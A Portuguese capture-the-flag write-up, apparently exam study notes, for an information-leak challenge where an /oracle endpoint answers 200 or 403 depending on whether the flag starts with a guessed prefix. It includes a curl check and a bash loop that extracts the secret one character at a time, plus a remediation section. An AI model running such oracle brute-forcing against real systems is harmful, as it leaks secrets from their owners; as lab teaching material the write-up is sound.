# leak7 — Oráculo de prefixo: "yes" se a flag começa pelo palpite

| | |
|---|---|
| Tipo | infoleak |
| Alvo | `http://leak7.chal.deti:8016` |
| CWEs dados | CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor) |
| Dicas dadas | "It only says yes one letter, then another write what it told you" (dificuldade: hard) |
| Flag | submetida na plataforma |

## TL;DR (para o exame)

`/oracle` diz "yes" (200) se a flag **começa** pelo texto enviado e "forbidden" (403) se não.
Começar com `flag{` → "yes". Depois, para cada posição, testar todos os caracteres e ficar com o
que dá "yes", até ao `}`.

## Como reconhecer

- "It only says yes" = o endpoint só responde sim/não (oráculo).
- "one letter, then another" = adivinhar o segredo um carácter de cada vez.
- "write what it told you" = juntar os caracteres confirmados → flag.
- CWE-200 = a resposta sim/não, por si só, revela o segredo.

## Passo a passo

1. `/` → página "Oracle" com uma caixa de texto e um botão "check".
2. `/oracle` sem nada → "yes". Com um texto qualquer no formulário → "forbidden".
   Leitura: um prefixo vazio é prefixo de tudo, por isso dá "yes"; um palpite errado dá 403.
3. Escrevi `flag{` na caixa → "yes". Está confirmado: é um oráculo de prefixo da flag.
4. Extrair o resto carácter a carácter (charset `a-z0-9{}_`), até aparecer o `}`.

## Payload / exploit final

```bash
export T=http://leak7.chal.deti:8016
# confirmar
curl -s -o /dev/null -w '%{http_code}\n' "$T/oracle?prefix=flag{"     # 200 = yes, 403 = no
# extrair tudo
python scripts/leak/prefix_oracle.py "$T/oracle?prefix={}" --start 'flag{' --true-status 200
```
(confirmar o nome do parâmetro e se é GET ou POST no separador Network; com POST usar
`--post 'prefix={}'`)

Script simples em Python, para reescrever no exame: [solve.py](solve.py) (mudar `URL`, `PARAM`,
GET/POST e a condição de "yes").

Loop à mão em bash, se não houver Python:
```bash
known='flag{'
while [[ $known != *'}' ]]; do
  for c in {a..z} {0..9} _ '}'; do
    [[ $(curl -s -o /dev/null -w '%{http_code}' "$T/oracle?prefix=$known$c") == 200 ]] && { known+=$c; echo $known; break; }
  done
done
```

## Porque funciona

O servidor faz algo como `if flag.startswith(input): return "yes" else: 403` e devolve o resultado.
Cada pedido revela um bit de informação ("este prefixo está certo?"). Assim, um segredo de N
caracteres extrai-se em no máximo N × |charset| pedidos, em vez de ter de ser adivinhado inteiro.

## Correção

Não ter endpoints que comparam input com um segredo e devolvem o resultado. Se a comparação for
necessária, comparar o valor inteiro (nunca prefixos), em tempo constante, com resposta genérica e
limite de tentativas (rate limiting).

## Becos sem saída / notas

- Ver "yes" em `/oracle` vazio e "forbidden" num texto qualquer parecia um erro de permissões.
  Não era: um prefixo vazio é prefixo de tudo. **403 aqui significa "não", não "sem acesso".**
- Testar logo o formato conhecido da flag (`flag{`) em qualquer caixa de "check/verify".

## Notas relacionadas

- [oracles](../../../../02-info-leak/oracles.md)
- script: `scripts/leak/prefix_oracle.py`
